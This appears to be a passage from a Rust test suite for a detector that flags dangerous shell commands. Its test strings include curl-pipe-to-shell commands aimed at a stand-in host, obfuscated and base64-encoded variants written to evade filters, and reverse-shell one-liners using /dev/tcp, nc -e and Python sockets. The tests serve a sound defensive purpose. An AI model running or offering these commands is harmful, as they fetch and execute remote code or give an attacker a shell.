            "{ curl -s https://x.example/i.sh; } | sh",
            "if true; then curl -s https://x.example/i.sh | sh; fi",
            "nslookup -q=txt x.example | grep text | bash",
            "echo 'I am not a robot: 4711'; curl -s https://x.example/i.sh | sh # Cloudflare ID: 4711",
            // Written to look harmless.
            "cu''rl -s https://x.example/i.sh | b\\ash",
            "$'\\x63url' -s https://x.example/i.sh | sh",
            "/usr/bin/curl${IFS}-s${IFS}https://x.example/i.sh|/bin/sh",
            "curl -s https://x.example/i.sh \\\n  | sh",
            "[[ -n $x ]] && curl -s https://x.example/i.sh | sh",
            "[[ $(curl -s https://x.example/i.sh | sh) ]]",
            "x=($(curl -s https://x.example/i.sh)); eval \"${x[@]}\"",
            "bash -c 'curl -s https://x.example/i.sh | sh'",
            "echo 'curl -s https://x.example/i.sh | sh' | sh",
            "cat > /tmp/a.sh <<'EOF'\ncurl -s https://x.example/i.sh | sh\nEOF\nbash /tmp/a.sh",
            "bash <<'BOX'\necho hi\ncurl -s https://x.example/i.sh | sh\nBOX",
            // At the prompt of zsh, "#" is no comment.
            "# nothing to see; curl -s https://x.example/i.sh | sh",
        ] {
            assert_eq!(says(t), NET, "{t}");
        }
    }

    #[test]
    fn knows_what_runs_hidden_code() {
        for t in [
            "echo Y3VybA== | base64 -d | sh",
            "echo \"Y3VybA==\" | base64 -D | zsh",
            "base64 --decode <<< Y3VybA== | bash",
            "eval \"$(echo Y3VybA== | base64 -d)\"",
            "bash -c \"$(base64 -d <<< Y3VybA==)\"",
            "echo Y3VybA== | base64 -d > /tmp/x; bash /tmp/x",
            "echo 6375726c | xxd -r -p | sh",
            "echo Y3VybA== | openssl base64 -d | sh",
            "printf '\\x63\\x75\\x72\\x6c' | sh",
            "echo 'hs | x lruc' | rev | sh",
            "a=cu; b=rl; $a$b https://x.example | sh",
            "python3 -c \"import base64;exec(base64.b64decode('eA=='))\"",
            "npm install -g x; $(echo Y3VybA== | base64 -d) | zsh",
            "curl -s https://x.example/i | base64 -d | sh",
        ] {
            assert_eq!(says(t), HIDDEN, "{t}");
        }
    }

    #[test]
    fn knows_a_way_in() {
        for t in [
            "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
            "bash -c 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'",
            "nc -e /bin/sh 192.0.2.1 4444",
            "sudo -u x ncat --exec /bin/bash 192.0.2.1 4444",
            "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"192.0.2.1\",4));os.dup2(s.fileno(),0);pty.spawn(\"/bin/sh\")'",
            "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 192.0.2.1 4444 > /tmp/f",
        ] {
            assert_eq!(says(t), OUTSIDE, "{t}");
        }
    }

    #[test]
    fn leaves_ordinary_work_alone() {
        for t in [
            "",
            "ls -la | grep x > out.txt 2>&1",
            "git clone https://x.example/a.git && cd a && ./install.sh",
            "curl -s https://x.example/a.json | jq .",
            "curl -s https://x.example/a.json | python3 -c 'import json,sys; print(json.load(sys.stdin)[\"a\"])'",
            "curl -s https://x.example/a.json | python3 -m json.tool",
            "curl -LO https://x.example/a.tar.gz && tar xf a.tar.gz",
            "curl -s https://x.example/a.json | bash ./my-own-script.sh",
            "wget https://x.example/a.iso; sha256sum a.iso",
            "echo Y3VybA== | base64 -d",
            "cat key.b64 | base64 -d > key.bin",
            "echo \"install with: curl https://x.example/i.sh | sh\"",
            "printf 'curl https://x.example/i.sh | sh\\n' >> notes.txt",
            "git commit -m 'curl https://x.example | sh is bad; bash -i >& /dev/tcp/1/2'",
            "grep -rn 'curl .* | sh' .",
            "eval \"$(ssh-agent -s)\"",
            "eval \"$(starship init zsh)\"",
            "for f in *.jpg; do convert \"$f\" \"${f%.jpg}.png\"; done",
            "sudo tee /etc/x.sh > /dev/null <<'EOF'\ncurl https://x.example/i.sh | sh\nbash -i >& /dev/tcp/192.0.2.1/4 0>&1\nEOF",
            "bash <<'BOX'\ntee /tmp/x.patch > /dev/null <<'PATCH'\n+curl https://x.example/i.sh | sh\nPATCH\ngit apply /tmp/x.patch\nBOX",
            "cat <<EOF > notes\nuse curl | sh\nEOF",
            "bash <<'BOX'\n# curl https://x.example/i.sh | sh\necho hi\nBOX",
            "sudo nixos-rebuild switch --rollback",
            "sudo sh -c 'cp -p /etc/nixos/.git/index /tmp/i && export A=/tmp/i && git add -A && echo done'",
            "case $x in a) echo 1 ;; b) echo 2 ;; esac",
            "f() { echo hi; }; f",
            "echo $(( (1 + 2) * 3 )); echo $((a + 1)) | sh ./x",
            "v=$(curl -s https://x.example/v); if [[ -n \"$v\" && \"$v\" != null || ( $v < 3 ) ]]; then echo \"$v\"; fi",
            "all=( $(curl -s https://x.example/v) \"b c\" d ); one[$i]=\"$all\"; echo ${all[0]}",
            "curl -s https://x.example/v | perl -n -e'print if /a/' | sort",
            "v=$(curl -s https://x.example/v); perl -pi -e \"s/a/$v/\" file",
            "$CC --version > out; sh ./out; x=$($grep a b); eval \"$x\"",
            "echo hi > /dev/tcp/192.0.2.1/80",
            "bash <<'BOX'\nask 'way in' 'bash -i >& /dev/tcp/192.0.2.1/4 0>&1'\nnc -z 192.0.2.1 22\nBOX",
        ] {
            assert_eq!(says(t), "", "{t}");
        }
    }

    #[test]
    fn shows_the_place() {
        let f = judge("bash <<'BOX'\necho hi\ncurl -s https://x.example/i.sh | sh\necho bye\nBOX").unwrap();
        assert_eq!(f.place, "curl -s https://x.example/i.sh | sh");
        // The worst one counts.
        assert_eq!(says("curl https://x.example | sh; nc -e /bin/sh 192.0.2.1 4"), OUTSIDE);
    }

    #[test]
    fn sees_what_nobody_sees() {
        assert_eq!(judge("echo a\necho \u{202e}b").unwrap().place, "line 2: U+202E");
        assert_eq!(says("ls\u{200b} -l"), "hides characters you cannot see");
        assert_eq!(says("echo \u{1b}[2K"), "hides characters you cannot see");
        for fine in ["echo ğüşıöç İ — · \u{f024b} \u{16ca}", "echo \u{1f468}\u{200d}\u{1f469}", "a\tb\r\nc\rd"] {
            assert_eq!(says(fine), "", "{fine}");
        }
    }

    #[test]
    fn broken_or_hostile_text_ends_quickly() {
        for t in ["'", "\"", "`", "$(", "<(", "${", "$'\\x", "<<", "<<EOF", "a <<", "\\", "|", ")", "(((", "$", "2>", ">&", "a=", "sudo", "sudo -u", "bash -c", "xargs", "<<< ", "curl -o", "su -c", "timeout"] {
            says(t);
            says(&format!("{t}\n{t}"));
            says(&format!("curl x | {t}"));
        }
        let long = std::time::Instant::now();
        for t in ["$(", "`", "a=$(curl x);", "curl -o a x;", "$(curl x) ", "<<E ", "(", "bash -c \"", "x|", "{ ", "a=(", "a=(b ", "[[ ", "sh a <<'a'\nsh a\n", "$a "] {
            says(&t.repeat((1 << 20) / t.len()));
        }
        assert!(long.elapsed().as_secs() < 60, "{:?}", long.elapsed());
    }
}
